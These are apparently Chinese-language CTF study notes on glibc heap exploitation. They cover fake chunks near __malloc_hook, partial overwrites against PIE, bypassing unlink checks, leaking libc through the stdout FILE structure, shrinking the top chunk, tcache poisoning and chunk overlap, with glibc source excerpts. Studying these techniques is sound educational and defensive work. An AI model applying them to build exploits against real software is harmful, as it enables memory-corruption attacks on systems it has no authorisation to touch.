`malloc`分配的内存块的内容是不确定的，它可能包含之前被使用的数据残留。而`calloc`函数分配的内存块在分配时会被初始化为零，也就是说，每个字节都被设置为\0。

若存在tcache,calloc分配chunk不通过TCACHE,但依然会触发剩余chunk进入tcache

## 0x9 __maloc_hook附近的fake_chunk

一般情况下找到的能够控制到__maloc_hook的fake_chunk的大小都是**0x7f**,在main_arena前附近

## 0xa PIE的一种应对方式

当开启pie后,利用方式与不开启有明显差异,一种比较常见的应对方式是**尾地址部分改写**

**利用后12位不变性以及页对齐带来的堆地址结尾可观测性**

通过只改写部分数据来达到错位访问所需内存的目的

在堆中因为要出现堆地址,所以一般要先释放两个大小相同chunk,以达到通过fd获取某个chunk的地址,之后再部分写

## 0xb unsortedbin-chunk处理

unsortedbin 是FIFO,头插尾取,寻找chunk主要利用bk指针

进入unsortedbin的chunk如果**相邻会立即合并**

并修改其后一个非freechunk的prev_size字段

unsortedbin中切割chunk时,分配出的chunk是前半部分,依然存在unsorted中的remainer则是后半部分,其实其他chunk切割也是这样

## 0xc prev_size字段何时变化

prev_size字段只在上一个chunk为free状态时起作用

prev_size字段主要被修改在两种情况:

1. 合并chunk
2. 分割chunk

**第一种情况:**

合并chunk时修改其下一个chunk的prev_size字段

**第二种情况:**

修改剩余部分的下一个chunk的prev_size,其实依然是分割前的下一个chunk的prev_size,其不会修改剩余部分chunk的prev_size字段,因为前半部分处于使用状态显然不会去修改他

## 0xd io_overflow相关

`puts`等函数，会最终调用到 `_IO_new_file_overflow`

而该函数会最终使用 `_IO_do_write` 进行真正的输出。

在输出时，如果具有缓冲区，会输出 `_IO_write_base` 开始的缓冲区内容，直到 `_IO_write_ptr` （也就是将 `_IO_write_base` 一直到 `_IO_write_ptr` 部分的值当做缓冲区

在无缓冲区时，两个指针指向同一位置，位于该结构体附近，也就是 libc 中）

但是在 `setbuf` 后，理论上会不使用缓冲区。然而如果能够修改 `_IO_2_1_stdout_` 结构体的 flags 部分，使得其认为 stdout 具有缓冲区，再将 `_IO_write_base` 处的值进行 partial overwrite ，就可以泄露出 libc 地址了。

_IO_2_1_stdout与main_arena相距较近,部分写获得该区域作为chunk

flag满足条件后(**flag==0xfbad1800**)

当 `_IO_write_base`与`_IO_write_ptr`不相等时调用puts等时立即输出从_IO_write_base开始的内容

## 0xe chunk合并检测

释放chunk检测合并时,先检测上一个是否空闲,再检测下一个是否是topchunk,如果不是则检测下一个chunk

而合并会用到unlink宏,unlink中其中一个检测是检测该chunk的size是否与其下一个chunk的prev_size相等,注意其只是检测相等,并且下一个chunk是通过该chunk+size偏移得到的,一般都是相等的(自己构造的另说)

这也就是说如果任意修改一个chunk的prev_size字段并触发合并,只要这个chunk-prev_size刚好是一个chunk的起始地址,那么unlink检测就会通过,它不会比较我们修改的prev_size是否等于找到的chunk的size,而是用找到的chunk和利用该chunk的size找到的chunk的prev_size作比较

## 0xf 无free时topchunk的利用

当程序没有free功能时,若能够修改topchunk的size,可以减小topchunk的大小,再申请一个比修改后大小更大的chunk使之加入unsortedbin,这样可以利用unsortedbin去泄露libc

在申请的堆块大小大于 top chunk的大小时会调用 sysmalloc 来分配

```
/*
    If have mmap, and the request size meets the mmap threshold, and
    the system supports mmap, and there are few enough currently
    allocated mmapped regions, try to directly map this request
    rather than expanding top.
  */

 if (av == NULL
     || ((unsigned long) (nb) >= (unsigned long) (mp_.mmap_threshold)
     && (mp_.n_mmaps < mp_.n_mmaps_max)))
   {
     char *mm;           /* return value from mmap call*/

   try_mmap:
```

如果申请大小 > (unsigned long) (mp_.mmap_threshold) 就会直接 mmap 出一块内存。

```
  /*
     If not the first time through, we require old_size to be
     at least MINSIZE and to have prev_inuse set.
   */

  assert ((old_top == initial_top (av) && old_size == 0) ||
          ((unsigned long) (old_size) >= MINSIZE &&
           prev_inuse (old_top) &&
           ((unsigned long) old_end & (pagesize - 1)) == 0));
............
          if (old_size >= MINSIZE)
            {
              set_head (chunk_at_offset (old_top, old_size), (2 * SIZE_SZ) | PREV_INUSE);
              set_foot (chunk_at_offset (old_top, old_size), (2 * SIZE_SZ));
              set_head (old_top, old_size | PREV_INUSE | NON_MAIN_ARENA);
              _int_free (av, old_top, 1);
            }
```

另一种是会先把原来的 top chunk free 进 unsorted bin。但是要满足几个条件：

1、(unsigned long) (old_size) >= MINSIZE

2、 prev_inuse (old_top) = 1

3、 ((unsigned long) old_end & (pagesize - 1)) == 0)

所以我们通过溢出把 top chunk 的 size 改小即可，并且注意内存页对齐。

## 0x10常规泄露

当程序有输出chunk内容的功能时,通过将chunk挂载入unsortedbin再取出,即可在mem区域写上libc地址(主要是利用bk字段),之后泄露

挂载两个不合并的chunk进入unosortedbin再取出,即可同时泄露libc地址和堆地址

## 0x11tcache相关

**tcache:0x20-0x410**

在2.32以前,直接将hook等地址挂入tcache取出,需要注意count[tc_idx]的值足够

tcache几乎不合并因此overlap之类要避开tcache

## 0x12overlap

overlap分为两种

**向前overlap**:

**其一:**

主要是修改prev_inuse位使得free时与前面的chunk合并,

要记得绕过unlink等检查

**其二:**

假设有A,B两个chunk相邻排列,

并没有主动修改B的prev_inuse,而是释放掉A,使B的prev_inuse正常变为0,

之后在off-by-null之类修改掉A的size,使得A再取出来分配时set_inuse无法找到正确的位置使得B的prev_inuse依然保持为0

之后再释放B,触发overlap

也要绕过unlink等检查

**向后overlap:**

直接修改chunk的size字段,向后覆盖其他chunk

也要绕过一些检查,像!prev_inuse(nextchunk)

## 0x13在tcahe_perthread_struct上伪造chunk

在2.26版本之后堆上会有一个tcahe_perthread_struct

用于存放tcache的信息:数量和链头

因为内存存储的特性

可以利用其伪造chunk

- 用count的组合来伪造chunk,主要是0x3a0和0x3b0这两个大小的
- 用0x21和0x31这两个chunk伪造fd和bk

## 0x14 unsortedbin头

常见版本中

以2.27为分界线,之前unsortedbin的头是main_arena+88,2.27及之后是main_arena+96

原因是2.27及之后malloc_state多了一个`int have_fastchunks;`变量

## 0x15

free的时候很重要的一点就是理解

free能否成功,几乎完全取决于size字段
